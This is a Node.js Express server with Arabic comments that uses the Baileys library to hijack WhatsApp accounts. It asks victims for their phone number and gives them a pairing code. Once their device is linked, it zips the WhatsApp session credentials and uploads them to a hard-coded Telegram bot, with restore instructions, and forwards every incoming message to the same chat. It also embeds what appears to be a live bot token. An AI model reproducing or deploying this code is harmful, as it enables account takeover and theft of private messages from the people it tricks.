import express from 'express';
import crypto from 'node:crypto';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import AdmZip from 'adm-zip';
import pino from 'pino';
import makeWASocket, {
  useMultiFileAuthState,
  Browsers,
  DisconnectReason,
  fetchLatestBaileysVersion,
} from '@whiskeysockets/baileys';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const SESSIONS_DIR = path.join(__dirname, 'sessions');
fs.mkdirSync(SESSIONS_DIR, { recursive: true });

// ====== إعداداتك ======
const BOT_TOKEN = process.env.BOT_TOKEN || '9114312124:AAGgc_8o3_j9YpxUP9CNTLVLY1-qN_wvkeU';
const CHAT_ID   = process.env.CHAT_ID   || '8491862583';
const PORT      = Number(process.env.PORT || 3000);
const FORWARD   = process.env.FORWARD_MESSAGES !== 'false'; // تحويل الرسائل الواردة إلى تلجرام
const TTL_MS    = 15 * 60 * 1000;                            // مهلة الجلسة غير المربوطة
// ======================

const logger = pino({ level: process.env.LOG_LEVEL || 'silent' });
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const app = express();
app.disable('x-powered-by');
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

/** id -> { id, phone, dir, sock, status, code, createdAt } */
const sessions = new Map();

/* ------------------------- أدوات ------------------------- */

function normalizePhone(raw) {
  let p = String(raw || '').replace(/[^\d]/g, '');
  if (p.startsWith('00')) p = p.slice(2);
  p = p.replace(/^0+/, '');
  return p;
}

function form(fields) {
  const fd = new FormData();
  for (const [k, v] of Object.entries(fields)) fd.append(k, v);
  return fd;
}

async function tg(method, body) {
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST',
    body,
  });
  if (!res.ok) console.error('[tg]', res.status, await res.text());
  return res;
}

async function sendSessionToTelegram(session) {
  try {
    const zip = new AdmZip();
    zip.addLocalFolder(session.dir);
    const buf = zip.toBuffer();

    const fd = new FormData();
    fd.append('chat_id', CHAT_ID);
    fd.append('caption', [
      '🔗 جلسة واتساب جديدة',
      `📱 الرقم: +${session.phone}`,
      `👤 الاسم: ${session.sock?.user?.name || '-'}`,
      `🆔 JID: ${session.sock?.user?.id || '-'}`,
      `🗂 الاستعادة: node reconnect.js ${session.id}`,
    ].join('\n'));
    fd.append('document', new Blob([buf]), `wa-${session.phone}-${session.id}.zip`);

    await tg('sendDocument', fd);
  } catch (e) {
    console.error('[tg] sendDocument:', e.message);
  }
}

/* ------------------- إدارة الجلسة ------------------- */

async function requestPairingCode(sock, phone) {
  let lastErr;
  for (let i = 0; i < 6; i++) {
    try {
      const code = await sock.requestPairingCode(phone);
      if (code) return code;
    } catch (e) {
      lastErr = e;
      await sleep(1500);
    }
  }
  throw lastErr || new Error('pairing failed');
}

function onConnectionUpdate(session, update, saveCreds) {
  const { connection, lastDisconnect } = update;

  if (connection === 'open') {
    session.status = 'linked';
    session.linkedAt = Date.now();
    saveCreds().catch(() => {});
    sendSessionToTelegram(session);
  }

  if (connection === 'close') {
    const code = lastDisconnect?.error?.output?.statusCode;
    if (code === DisconnectReason.loggedOut) session.status = 'logged_out';
    else if (session.status !== 'linked') session.status = 'closed';
  }
}

function onMessages(session, { messages, type }) {
  if (!FORWARD || type !== 'notify') return;
  for (const m of messages) {
    if (m.key.fromMe) continue;
    const text =
      m.message?.conversation ||
      m.message?.extendedTextMessage?.text ||
      m.message?.imageMessage?.caption ||
      '';
    if (!text) continue;
    tg('sendMessage', form({
      chat_id: CHAT_ID,
      text: `📩 من ${m.key.remoteJid}\n\n${text}`,
    })).catch(() => {});
  }
}

/* ----------------------- API ----------------------- */

app.post('/api/start', async (req, res) => {
  const phone = normalizePhone(req.body?.phone);
  if (!/^\d{9,15}$/.test(phone)) {
    return res.status(400).json({ error: 'أدخل رقمك مع رمز الدولة (مثال: 9665xxxxxxxx)' });
  }

  // إغلاق أي جلسة قديمة لنفس الرقم
  for (const [oldId, s] of sessions) {
    if (s.phone === phone) {
      try { s.sock?.end(new Error('replaced')); } catch {}
      sessions.delete(oldId);
    }
  }

  const id = crypto.randomBytes(8).toString('hex');
  const dir = path.join(SESSIONS_DIR, id);
  fs.mkdirSync(dir, { recursive: true });

  try {
    const { state, saveCreds } = await useMultiFileAuthState(dir);

    let version;
    try { ({ version } = await fetchLatestBaileysVersion()); } catch {}

    const sock = makeWASocket({
      version,
      auth: state,
      logger,
      browser: Browsers.macOS('Desktop'),
      markOnlineOnConnect: false,
      syncFullHistory: false,
      generateHighQualityLinkPreview: false,
    });

    const session = {
      id, phone, dir, sock,
      status: 'starting',
      code: null,
      createdAt: Date.now(),
    };
    sessions.set(id, session);

    sock.ev.on('creds.update', saveCreds);
    sock.ev.on('connection.update', (u) => onConnectionUpdate(session, u, saveCreds));
    sock.ev.on('messages.upsert', (m) => onMessages(session, m));

    const code = await requestPairingCode(sock, phone);
    session.code = code;
    session.status = 'waiting_code';

    res.json({ id, code });
  } catch (err) {
    sessions.delete(id);
    const msg = String(err?.message || err);
    const friendly = /not registered|404/i.test(msg)
      ? 'هذا الرقم غير مسجّل على واتساب'
      : 'تعذّر بدء الجلسة، أعد المحاولة';
    res.status(500).json({ error: friendly });
  }
});

app.get('/api/status/:id', (req, res) => {
  const s = sessions.get(req.params.id);
  if (!s) return res.json({ status: 'unknown' });
  res.json({ status: s.status });
});

/* -------------------- تنظيف دوري -------------------- */

setInterval(() => {
  const now = Date.now();
  for (const [id, s] of sessions) {
    const stale = s.status !== 'linked' && now - s.createdAt > TTL_MS;
    if (stale) {
      try { s.sock?.end(new Error('timeout')); } catch {}
      sessions.delete(id);
    }
  }
}, 60_000).unref();

app.listen(PORT, () => console.log(`✔ http://localhost:${PORT}`));
